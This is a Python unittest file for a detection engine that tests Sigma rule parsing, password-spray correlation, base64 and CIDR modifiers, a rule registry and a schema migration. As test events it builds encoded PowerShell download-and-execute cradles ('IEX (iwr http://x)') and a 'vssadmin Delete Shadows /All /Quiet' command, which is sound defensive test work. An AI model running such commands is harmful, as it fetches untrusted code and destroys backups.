"""Phase 2 — Sigma rule management: correlations, new modifiers, error lines, the sample set
(each file loads completely or is rejected precisely), the rule registry (import, enable /
disable, states, delete) and schema v3. Pure Python (no Qt)."""
from __future__ import annotations

import base64
import copy
import json
import shutil
import sqlite3
import tempfile
import textwrap
import time
import unittest
from pathlib import Path

from src.core.config_loader import DEFAULT_THRESHOLDS
from src.core.database import _MIGRATION_V1, _MIGRATION_V2, MIGRATIONS, Database
from src.core.models import LogEvent
from src.engines import sigma_rules as sg
from src.engines.detection_engine import CorrelationRule, DetectionEngine
from src.engines.rule_registry import DISABLED_KEY, RuleRegistry, load_disabled, summary_text

SAMPLES = Path(__file__).parent / "fixtures" / "sigma_samples"
T0 = 1_800_000_000.0


def failed_logon(user: str, ip: str, ts: float, host: str = "DC-01") -> LogEvent:
    raw = {"EventID": 4625, "TargetUserName": user, "IpAddress": ip, "LogonType": "3", "Computer": host}
    return LogEvent(ts=ts, severity="WARNING", os_source="Windows", category="Auth Failure", summary="fail",
                    raw=json.dumps(raw), channel="Security", event_id="4625", host=host, username=user,
                    source_ip=ip)


def proc(cmd: str, image: str = "C:\\Windows\\System32\\cmd.exe", ts: float = T0, **raw_extra) -> LogEvent:
    raw = {"EventID": 4688, "CommandLine": cmd, "NewProcessName": image, **raw_extra}
    return LogEvent(ts=ts, severity="INFO", os_source="Windows", category="Process Execution", summary="p",
                    raw=json.dumps(raw), channel="Security", event_id="4688", host="LAB-PC-04",
                    command_line=cmd, file_path=image)


def write_rules(folder: Path, name: str, text: str) -> Path:
    folder.mkdir(parents=True, exist_ok=True)
    p = folder / name
    p.write_text(textwrap.dedent(text), encoding="utf-8")
    return p


BASE = """\
title: Failed logon
name: failed_logon
id: aaaaaaaa-0000-4000-8000-000000000001
logsource: {product: windows, service: security}
detection:
  sel: {EventID: 4625}
  condition: sel
level: low
"""


def corr_doc(ctype: str = "value_count", cond: str = "gte: 5\n    field: TargetUserName", extra: str = "",
             timespan: str = "10m", rules: str = "failed_logon") -> str:
    return f"""---
title: Spray
id: bbbbbbbb-0000-4000-8000-000000000002
correlation:
  type: {ctype}
  rules: [{rules}]
  group-by: [IpAddress]
  timespan: {timespan}
  condition:
    {cond}
{extra}
level: high
tags: [attack.credential-access, attack.t1110.003]
cerberus:
  rule_id: SPRAY_SIGMA_01
"""


class _EngineCase(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="cerberus_rules_"))
        self.rules_dir = self.tmp / "rules"
        self.rules_dir.mkdir()
        self.th = copy.deepcopy(DEFAULT_THRESHOLDS)
        self.th["password_spraying"]["enabled"] = False    # the built-in spraying rule sees the same events

    def tearDown(self) -> None:
        shutil.rmtree(self.tmp, ignore_errors=True)

    def engine(self, text: str | None = None, name: str = "r.yml") -> DetectionEngine:
        if text is not None:
            write_rules(self.rules_dir, name, text)
        return DetectionEngine(self.th, sigma_dirs=[(self.rules_dir, False)])

    @staticmethod
    def ids(out) -> list[str]:
        return [p.alert.rule_id for p in out.alerts]


# ---------------------------------------------------------------------------------- correlations
class CorrelationTests(_EngineCase):
    def test_value_count_fires_once_at_threshold_per_group(self) -> None:
        eng = self.engine(BASE + corr_doc())
        users = ["a", "b", "c", "d"]
        out = eng.evaluate([failed_logon(u, "10.0.0.9", T0 + i) for i, u in enumerate(users)])
        self.assertEqual(self.ids(out), [], "4 distinct users < gte 5")
        out = eng.evaluate([failed_logon("a", "10.0.0.9", T0 + 5)])          # repeat user: still 4 distinct
        self.assertEqual(self.ids(out), [])
        out = eng.evaluate([failed_logon("e", "10.0.0.9", T0 + 6)])
        self.assertEqual(self.ids(out), ["SPRAY_SIGMA_01"])
        p = out.alerts[0]
        self.assertEqual(p.alert.severity, "HIGH")
        self.assertEqual([t.technique_id for t in p.alert.mitre], ["T1110.003"])
        ev = json.loads(p.alert.evidence_json)["correlation"]
        self.assertEqual((ev["type"], ev["count"], ev["group"]), ("value_count", 5, "IpAddress=10.0.0.9"))
        self.assertEqual(ev["values"], ["a", "b", "c", "d", "e"])
        self.assertEqual(len(p.events), 6, "every event in the window is linked as evidence")
        self.assertIn("5 distinct TargetUserName values for IpAddress=10.0.0.9 within 10m", p.alert.summary)
        # building block: the base rule raises nothing itself
        self.assertNotIn("SIGMA_AAAAAAAA", self.ids(out))
        out = eng.evaluate([failed_logon("f", "10.0.0.9", T0 + 7)])
        self.assertEqual(self.ids(out), [], "cooldown: one alert per group")
        out = eng.evaluate([failed_logon(u, "10.0.0.77", T0 + 8 + i) for i, u in enumerate("vwxyz")])
        self.assertEqual(self.ids(out), ["SPRAY_SIGMA_01"], "a second source is its own group")

    def test_window_slides(self) -> None:
        eng = self.engine(BASE + corr_doc())
        eng.evaluate([failed_logon(u, "10.0.0.9", T0 + i) for i, u in enumerate("abcd")])
        out = eng.evaluate([failed_logon("e", "10.0.0.9", T0 + 601 + 3)])   # a-d fell out of the 10 m window
        self.assertEqual(self.ids(out), [])

    def test_event_count_gt(self) -> None:
        eng = self.engine(BASE + corr_doc("event_count", "gt: 3", timespan="1m"))
        out = eng.evaluate([failed_logon("x", "10.0.0.5", T0 + i) for i in range(3)])
        self.assertEqual(self.ids(out), [])
        out = eng.evaluate([failed_logon("x", "10.0.0.5", T0 + 4)])
        self.assertEqual(self.ids(out), ["SPRAY_SIGMA_01"])

    def test_generate_true_keeps_base_alerts(self) -> None:
        text =BASE + corr_doc().replace("  timespan: 10m", "  timespan: 10m\n  generate: true")
        eng = self.engine(text)
        out = eng.evaluate([failed_logon("a", "10.0.0.9", T0)])
        self.assertEqual(self.ids(out), ["SIGMA_AAAAAAAA"])
        self.assertTrue(next(r for r in eng.active_rules() if r["rule_id"] == "SIGMA_AAAAAAAA")["generate"])

    def test_state_survives_reload(self) -> None:
        eng = self.engine(BASE + corr_doc())
        eng.evaluate([failed_logon(u, "10.0.0.9", T0 + i) for i, u in enumerate("abcd")])
        eng.load_sigma()                                   # hot reload: same rule, same shape
        out = eng.evaluate([failed_logon("e", "10.0.0.9", T0 + 5)])
        self.assertEqual(self.ids(out), ["SPRAY_SIGMA_01"])

    def test_switched_off_base_still_feeds_correlation(self) -> None:
        text = BASE + corr_doc().replace("  timespan: 10m", "  timespan: 10m\n  generate: true")
        eng = self.engine(text)
        eng.set_user_disabled({"SIGMA_AAAAAAAA"})
        out = eng.evaluate([failed_logon(u, "10.0.0.9", T0 + i) for i, u in enumerate("abcde")])
        self.assertEqual(self.ids(out), ["SPRAY_SIGMA_01"], "base silenced, correlation still counts")
        eng2 = self.engine(text)
        eng2.set_user_disabled({"SPRAY_SIGMA_01"})
        out = eng2.evaluate([failed_logon(u, "10.0.0.9", T0 + i) for i, u in enumerate("abcde")])
        self.assertEqual(self.ids(out).count("SPRAY_SIGMA_01"), 0)
        self.assertEqual(self.ids(out).count("SIGMA_AAAAAAAA"), 5, "base alerts once per user (default dedup)")

    def test_requires_inherited_from_base(self) -> None:
        eng = self.engine(BASE + corr_doc())
        corr = next(r for r in eng.rules if isinstance(r, CorrelationRule))
        self.assertEqual(corr.requires, ("security_log",))

    def test_rejections(self) -> None:
        cases = {
            "temporal": (corr_doc("temporal"), "unsupported", "'temporal' correlations are not supported"),
            "lt": (corr_doc(cond="lt: 5\n    field: TargetUserName"), "unsupported", "'lt' is not supported"),
            "nofield": (corr_doc(cond="gte: 5"), "invalid", "value_count needs the field"),
            "timespan": (corr_doc(timespan="ten minutes"), "invalid", "timespan 'ten minutes'"),
            "badref": (corr_doc(rules="nope"), "invalid", "no loaded rule named or with id 'nope'"),
        }
        for key, (doc, state, fragment) in cases.items():
            with self.subTest(key):
                shutil.rmtree(self.rules_dir)
                eng = self.engine(BASE + doc)
                (entry,) = eng.sigma_report.entries
                self.assertEqual(entry.state, state)
                self.assertIn(fragment, entry.error)
                self.assertIsNotNone(entry.line)
                self.assertEqual([r for r in eng.rules if r.kind != "python"], [],
                                 "the whole file is rejected: its base rule must not load half-translated")

    def test_chained_correlation_unsupported(self) -> None:
        second = corr_doc().replace("bbbbbbbb", "cccccccc").replace("SPRAY_SIGMA_01", "CHAIN_01") \
            .replace("rules: [failed_logon]", "rules: [SPRAY_SIGMA_01]")
        eng = self.engine(BASE + corr_doc() + second)
        (entry,) = eng.sigma_report.entries
        self.assertEqual(entry.state, "unsupported")
        self.assertIn("chained correlations", entry.error)


# ---------------------------------------------------------------------------------- new modifiers
def one_rule(detection: str, logsource: str = "{product: windows, category: process_creation}") -> sg.SigmaRuleDef:
    text = f"title: T\nlogsource: {logsource}\ndetection:\n{textwrap.indent(textwrap.dedent(detection), '  ')}\n"
    (r,) = sg.load_rule_text(text, "t.yml")
    return r


def hits(r: sg.SigmaRuleDef, e: LogEvent) -> bool:
    return r.matches(sg.EventView(e))


class NewModifierTests(unittest.TestCase):
    def test_base64offset_finds_value_at_any_offset(self) -> None:
        r = one_rule("s:\n  CommandLine|base64offset|contains: 'IEX ('\ncondition: s")
        for pad in ("", "a", "ab"):
            blob = base64.b64encode((pad + "IEX (New-Object Net.WebClient)").encode()).decode()
            self.assertTrue(hits(r, proc(f"powershell -enc {blob}")), pad)
        self.assertFalse(hits(r, proc("powershell -enc " + base64.b64encode(b"Get-Date").decode())))

    def test_wide_base64offset_for_powershell_encodedcommand(self) -> None:
        r = one_rule("s:\n  CommandLine|wide|base64offset|contains: 'IEX ('\ncondition: s")
        blob = base64.b64encode("$x=1; IEX (gc c:\\x.txt)".encode("utf-16-le")).decode()
        self.assertTrue(hits(r, proc(f"powershell.exe -EncodedCommand {blob}")))

    def test_base64_exact_encoding(self) -> None:
        r = one_rule("s:\n  CommandLine|base64|contains: 'whoami'\ncondition: s")
        self.assertTrue(hits(r, proc("x " + base64.b64encode(b"whoami").decode() + " y")))

    def test_cidr(self) -> None:
        r = one_rule("s:\n  DestinationIp|cidr: ['10.0.0.0/8', 'fd00::/8']\ncondition: s",
                     "{product: windows, category: network_connection}")
        e = lambda ip: proc("x", DestinationIp=ip)  # noqa: E731
        self.assertTrue(hits(r, e("10.20.30.40")))
        self.assertTrue(hits(r, e("fd12::1")))
        self.assertFalse(hits(r, e("8.8.8.8")))
        self.assertFalse(hits(r, e("-")))

    def test_exists(self) -> None:
        yes = one_rule("s:\n  ParentImage|exists: true\ncondition: s")
        no = one_rule("s:\n  ParentImage|exists: false\ncondition: s")
        with_parent = proc("x", ParentProcessName="C:\\x.exe")
        self.assertTrue(hits(yes, with_parent))
        self.assertFalse(hits(no, with_parent))
        self.assertTrue(hits(no, proc("x")))

    def test_numeric_comparisons_including_hex(self) -> None:
        r = one_rule("s:\n  LogonType|gte: 10\ncondition: s")
        self.assertTrue(hits(r, proc("x", LogonType="10")))
        self.assertFalse(hits(r, proc("x", LogonType="3")))
        self.assertTrue(hits(one_rule("s:\n  Status|gt: 100\ncondition: s"), proc("x", Status="0xC000006A")))
        self.assertFalse(hits(r, proc("x", LogonType="n/a")))

    def test_bad_modifier_combinations_are_invalid(self) -> None:
        for det, fragment in (("CommandLine|base64offset: x", "must be followed by 'contains'"),
                              ("CommandLine|cidr|contains: 10.0.0.0/8", "'cidr' cannot be combined"),
                              ("CommandLine|cidr: not-a-net", "bad network"),
                              ("CommandLine|gt: abc", "needs a number"),
                              ("CommandLine|exists: maybe", "single true/false")):
            with self.subTest(det), self.assertRaises(sg.SigmaError) as cm:
                one_rule(f"s:\n  {det}\ncondition: s")
            self.assertEqual(cm.exception.state, "invalid")
            self.assertIn(fragment, str(cm.exception))


class DerivedIdTests(unittest.TestCase):
    """Public rule sets reuse Sigma id prefixes; derived ids must not reject the second file."""

    def test_shared_prefix_gets_stable_suffix(self) -> None:
        tmp = Path(tempfile.mkdtemp(prefix="cerberus_ids_"))
        try:
            def doc(sid: str, img: str) -> str:
                return (f"title: T {img}\nid: {sid}\nlogsource: {{product: windows, category: process_creation}}\n"
                        f"detection:\n  sel:\n    Image|endswith: '\\{img}'\n  condition: sel\nlevel: medium\n")
            (tmp / "a.yml").write_text(doc("7e9cf7b6-e827-11ed-a05b-0242ac120003", "a.exe"), encoding="utf-8")
            (tmp / "b.yml").write_text(doc("7e9cf7b6-e827-11ed-a05b-15959c120003", "b.exe"), encoding="utf-8")
            (tmp / "c.yml").write_text(doc("0f0e0d0c-1111-4222-8333-444455556666", "c.exe"), encoding="utf-8")
            rep = sg.load_rule_dirs([(tmp, False)])
            self.assertEqual({e.state for e in rep.entries}, {"loaded"})
            ids = sorted(r.rule_id for r in rep.rules)
            self.assertEqual(ids[0], "SIGMA_0F0E0D0C", "no collision: the short form is kept")
            self.assertTrue(all(i.startswith("SIGMA_7E9CF7B6_") and len(i) == 19 for i in ids[1:]), ids)
            self.assertNotEqual(ids[1], ids[2])
            again = sorted(r.rule_id for r in sg.load_rule_dirs([(tmp, False)]).rules)
            self.assertEqual(ids, again, "deterministic")
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


class DeferredLoadTests(_EngineCase):
    def test_deferred_engine_loads_on_ensure(self) -> None:
        write_rules(self.rules_dir, "r.yml", BASE)
        eng = DetectionEngine(self.th, sigma_dirs=[(self.rules_dir, False)], defer_sigma=True)
        self.assertEqual([r for r in eng.rules if r.kind != "python"], [], "nothing parsed at construction")
        self.assertFalse(eng.ensure_sigma(timeout=0.01), "a waiter does not load it itself")
        self.assertTrue(eng.ensure_sigma())
        self.assertIn("SIGMA_AAAAAAAA", {r.rule_id for r in eng.rules})
        self.assertTrue(eng.ensure_sigma(timeout=0.01))


class ErrorLineTests(unittest.TestCase):
    def test_line_points_at_the_offending_key(self) -> None:
        text = "title: T\nlogsource:\n  category: process_creation\ndetection:\n  sel:\n    Image: x\n" \
               "    CommandLine|contians: y\n  condition: sel\n"
        with self.assertRaises(sg.SigmaError) as cm:
            sg.load_rule_text(text, "x.yml")
        self.assertEqual(cm.exception.line, 7)

    def test_yaml_error_line(self) -> None:
        with self.assertRaises(sg.SigmaError) as cm:
            sg.load_rule_text("title: T\nlogsource:\n  product: windows\n   category: x\n", "x.yml")
        self.assertEqual(cm.exception.line, 4)


# ---------------------------------------------------------------------------------- sample set
EXPECTED = {
    "proc_whoami_all.yml": ("loaded", None),
    "proc_encoded_iex.yml": ("loaded", None),
    "proc_shadow_delete_windash.yml": ("loaded", None),
    "ps_amsi_bypass.yml": ("loaded", None),
    "net_conn_private_rdp.yml": ("loaded", None),
    "file_startup_lnk_exists.yml": ("loaded", None),
    "linux_sudo_shell.yml": ("loaded", None),
    "corr_spray_value_count.yml": ("loaded", None),
    "corr_temporal.yml": ("unsupported", "'temporal' correlations are not supported"),
    "corr_bad_reference.yml": ("invalid", "no loaded rule named or with id 'rule_that_does_not_exist'"),
    "agg_count_by_ip.yml": ("unsupported", "aggregation conditions"),
    "registry_run_key.yml": ("unsupported", "'registry_set' events are not collected"),
    "remote_thread.yml": ("unsupported", "'create_remote_thread' events are not collected"),
    "proc_expand_admins.yml": ("unsupported", "modifier 'expand' is not supported"),
    "proc_fieldref.yml": ("unsupported", "modifier 'fieldref' is not supported"),
    "collection_global.yml": ("unsupported", "rule collections"),
    "multi_condition.yml": ("unsupported", "a list of several conditions"),
    "proc_wide_without_base64.yml": ("unsupported", "'wide' without base64"),
    "bad_modifier_typo.yml": ("invalid", "unknown modifier(s) contians"),
    "bad_yaml.yml": ("invalid", "invalid YAML"),
}


class SampleSetTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.report = sg.load_rule_dirs([(SAMPLES, False)])
        cls.engine = DetectionEngine(copy.deepcopy(DEFAULT_THRESHOLDS), sigma_dirs=[(SAMPLES, False)])

    def test_every_file_has_its_expected_outcome(self) -> None:
        by_file: dict[str, list[sg.FileEntry]] = {}
        for e in self.report.entries:
            by_file.setdefault(Path(e.path).name, []).append(e)
        self.assertEqual(sorted(by_file), sorted(EXPECTED), "every sample file is accounted for")
        for name, (state, fragment) in EXPECTED.items():
            with self.subTest(name):
                entries = by_file[name]
                self.assertTrue(all(e.state == state for e in entries), [(e.state, e.error) for e in entries])
                if fragment:
                    self.assertEqual(len(entries), 1, "a rejected file is one entry, no rule from it loads")
                    self.assertIn(fragment, entries[0].error)
                    self.assertIsNotNone(entries[0].line, "rejections give a line")

    def test_nothing_from_a_rejected_file_is_loaded(self) -> None:
        rejected = {e.path for e in self.report.entries if e.state != "loaded"}
        loaded_paths = {r.path for r in [*self.report.rules, *self.report.correlations]}
        self.assertFalse(rejected & loaded_paths)

    def test_loaded_samples_fire_on_matching_events_only(self) -> None:
        eng = self.engine
        blob = base64.b64encode("IEX (iwr http://x)".encode("utf-16-le")).decode()
        cases = [
            (proc("whoami /all /fo list", "C:\\Windows\\System32\\whoami.exe"), "SIGMA_0B6C5E2A"),
            (proc(f"powershell -EncodedCommand {blob}", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"),
             "SIGMA_1C2D3E4F"),
            (proc("vssadmin.exe Delete Shadows /All /Quiet", "C:\\Windows\\System32\\vssadmin.exe"), "SIGMA_2D3E4F50"),
        ]
        for e, rid in cases:
            with self.subTest(rid):
                self.assertIn(rid, [p.alert.rule_id for p in eng.evaluate([e]).alerts])
        quiet = [proc("whoami", "C:\\Windows\\System32\\whoami.exe", ts=T0 + 100),
                 proc("vssadmin list shadows", "C:\\Windows\\System32\\vssadmin.exe", ts=T0 + 101)]
        self.assertEqual(eng.evaluate(quiet).alerts, [])


# ---------------------------------------------------------------------------------- registry + schema
class _Cfg:
    def __init__(self, th: dict) -> None:
        self.thresholds = th


class RegistryTests(_EngineCase):
    def setUp(self) -> None:
        super().setUp()
        self.db = Database(self.tmp / "siem_logs.db")
        self.db.migrate()
        self.custom = self.tmp / "custom"
        self.eng = DetectionEngine(self.th, sigma_dirs=[(self.custom, False)])
        self.reg = RuleRegistry(self.db, _Cfg(self.th), self.eng, custom_dir=self.custom)
        # this machine: Security log readable, nothing else
        self.reg._flags = (time.monotonic() + 3600, {"security_log": True, "file_monitor": True})

    def tearDown(self) -> None:
        self.db.close_all()
        super().tearDown()

    def rows(self) -> dict[str, dict]:
        return {r["key"]: r for r in self.db.list_detection_rules()}

    def test_sync_states_for_builtin_rules(self) -> None:
        summary = self.reg.sync()
        rows = self.rows()
        self.assertEqual(rows["BRUTE_FORCE_01"]["state"], "Active")
        self.assertEqual(rows["ENCODED_PS_01"]["state"], "Blind")
        self.assertIn("script block logging", rows["ENCODED_PS_01"]["detail"].lower())
        self.assertEqual(rows["TEMP_EXEC_01"]["state"], "Active")
        self.assertEqual(rows["BRUTE_FORCE_01"]["mitre"][0]["technique_id"], "T1110.001")
        self.assertTrue(rows["BRUTE_FORCE_01"]["mitre"][0]["name"])
        c = summary["counts"]
        self.assertEqual(c["Active"] + c["Blind"] + c["Disabled"], len(self.eng.python_rules))
        self.assertEqual(rows["PASSWORD_SPRAY_01"]["state"], "Disabled")
        self.assertTrue(summary_text(summary).startswith("Detections: "))

    def test_import_reports_each_file_and_audits(self) -> None:
        src = self.tmp / "incoming"
        write_rules(src, "spray.yml", BASE + corr_doc())
        shutil.copy(SAMPLES / "registry_run_key.yml", src / "registry_run_key.yml")
        shutil.copy(SAMPLES / "bad_yaml.yml", src / "bad_yaml.yml")
        (src / "notes.txt").write_text("not a rule")
        res = self.reg.import_paths([str(src / "spray.yml"), str(src / "registry_run_key.yml"),
                                     str(src / "bad_yaml.yml"), str(src / "notes.txt")], "tester")
        self.assertEqual((res.copied, res.replaced), (3, 0))
        self.assertEqual(res.states, {"loaded": 2, "unsupported": 1, "invalid": 1})
        self.assertEqual(len(res.skipped), 1)
        self.assertEqual({p["file"] for p in res.problems}, {"registry_run_key.yml", "bad_yaml.yml"})
        self.assertTrue((self.custom / "spray.yml").exists())
        self.assertIn("SPRAY_SIGMA_01", [r.rule_id for r in self.eng.rules], "live without restart")
        rows = self.rows()
        self.assertEqual(rows["SPRAY_SIGMA_01"]["state"], "Active")
        self.assertEqual(rows["SPRAY_SIGMA_01"]["kind"], "correlation")
        self.assertIn("Building block for SPRAY_SIGMA_01", rows["SIGMA_AAAAAAAA"]["detail"])
        bad = rows[f"file:{self.custom / 'bad_yaml.yml'}"]
        self.assertEqual((bad["state"], bad["line"]), ("Invalid", 4))
        self.assertFalse(bad["error"].startswith("bad_yaml.yml"), "file name is shown separately")
        unsup = rows[f"file:{self.custom / 'registry_run_key.yml'}"]
        self.assertEqual(unsup["state"], "Unsupported")
        audit = self.db.list_audit(5)
        self.assertEqual(audit[0].action, "RULES_IMPORT")
        self.assertIn("2 loaded, 1 invalid, 1 unsupported", audit[0].details)
        # re-import replaces, folder import keeps structure
        res2 = self.reg.import_paths([str(src / "spray.yml")])
        self.assertEqual((res2.copied, res2.replaced), (0, 1))
        res3 = self.reg.import_paths([str(SAMPLES)])
        self.assertTrue((self.custom / "sigma_samples" / "proc_whoami_all.yml").exists())
        self.assertGreater(res3.states.get("unsupported", 0), 5)

    def test_disable_persists_and_stops_the_rule(self) -> None:
        self.reg.sync()
        self.reg.set_enabled("BRUTE_FORCE_01", False, "tester")
        self.assertEqual(self.rows()["BRUTE_FORCE_01"]["state"], "Disabled")
        self.assertIn("BRUTE_FORCE_01", load_disabled(self.db))
        burst = [failed_logon("j.doe", "10.0.0.50", T0 + i) for i in range(8)]
        self.assertNotIn("BRUTE_FORCE_01", self.ids(self.eng.evaluate(burst)))
        # a new engine (restart) picks the switch up from the DB
        eng2 = DetectionEngine(self.th, sigma_dirs=[(self.custom, False)])
        RuleRegistry(self.db, _Cfg(self.th), eng2, custom_dir=self.custom).sync()
        self.assertIn("BRUTE_FORCE_01", eng2.user_disabled)
        self.reg.set_enabled("BRUTE_FORCE_01", True)
        self.assertEqual(self.rows()["BRUTE_FORCE_01"]["state"], "Active")
        self.assertEqual([a.action for a in self.db.list_audit(2)], ["RULE_ENABLE", "RULE_DISABLE"])
        with self.assertRaises(LookupError):
            self.reg.set_enabled("NOPE_01", False)

    def test_config_switch_and_auto_disable_show_as_disabled(self) -> None:
        th = copy.deepcopy(self.th)
        th["encoded_command"]["enabled"] = False
        self.eng.update_thresholds(th)
        self.eng.disabled["BRUTE_FORCE_01"] = "100 errors within 10 minutes"
        self.reg.sync()
        rows = self.rows()
        self.assertIn("encoded_command.enabled", rows["ENCODED_PS_01"]["detail"])
        self.assertIn("100 errors", rows["BRUTE_FORCE_01"]["detail"])
        self.assertIn("password_spraying.enabled", rows["PASSWORD_SPRAY_01"]["detail"])

    def test_delete_only_custom_files(self) -> None:
        write_rules(self.custom, "mine.yml", BASE)
        self.reg.sync(reload=True)
        self.assertIn("SIGMA_AAAAAAAA", self.rows())
        self.reg.delete_custom_file(str(self.custom / "mine.yml"))
        self.assertNotIn("SIGMA_AAAAAAAA", self.rows())
        with self.assertRaises(PermissionError):
            self.reg.delete_custom_file(str(SAMPLES / "bad_yaml.yml"))

    def test_switch_survives_a_broken_file(self) -> None:
        p = write_rules(self.custom, "mine.yml", BASE)
        self.reg.sync(reload=True)
        self.reg.set_enabled("SIGMA_AAAAAAAA", False)
        p.write_text("title: [broken\n")
        self.reg.sync(reload=True)
        p.write_text(BASE)
        self.reg.sync(reload=True)
        self.assertEqual(self.rows()["SIGMA_AAAAAAAA"]["state"], "Disabled")


class MigrationV3Tests(unittest.TestCase):
    def test_v2_to_v3_backup_and_table(self) -> None:
        tmp = Path(tempfile.mkdtemp(prefix="cerberus_v3_"))
        try:
            path = tmp / "siem_logs.db"
            conn = sqlite3.connect(path)
            conn.executescript(f"BEGIN;\n{_MIGRATION_V1}\nPRAGMA user_version = 1;\nCOMMIT;")
            conn.executescript(f"BEGIN;\n{_MIGRATION_V2}\nPRAGMA user_version = 2;\nCOMMIT;")
            conn.close()
            db = Database(path)
            self.assertEqual(db.migrate(), len(MIGRATIONS))
            self.assertGreaterEqual(len(MIGRATIONS), 3)
            self.assertTrue(Path(f"{path}.v2.bak").exists())
            c = db.connect()
            self.assertEqual(c.execute("PRAGMA integrity_check").fetchone()[0], "ok")
            cols = {r[1] for r in c.execute("PRAGMA table_info(detection_rules)")}
            self.assertTrue({"key", "rule_id", "state", "enabled", "path", "line", "error"} <= cols)
            with self.assertRaises(sqlite3.IntegrityError):
                db.replace_detection_rules([{"key": "x", "kind": "sigma", "title": "t", "state": "Bogus"}])
            self.assertEqual(db.migrate(), len(MIGRATIONS), "re-run is a no-op")
            db.close_all()
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


if __name__ == "__main__":
    unittest.main()
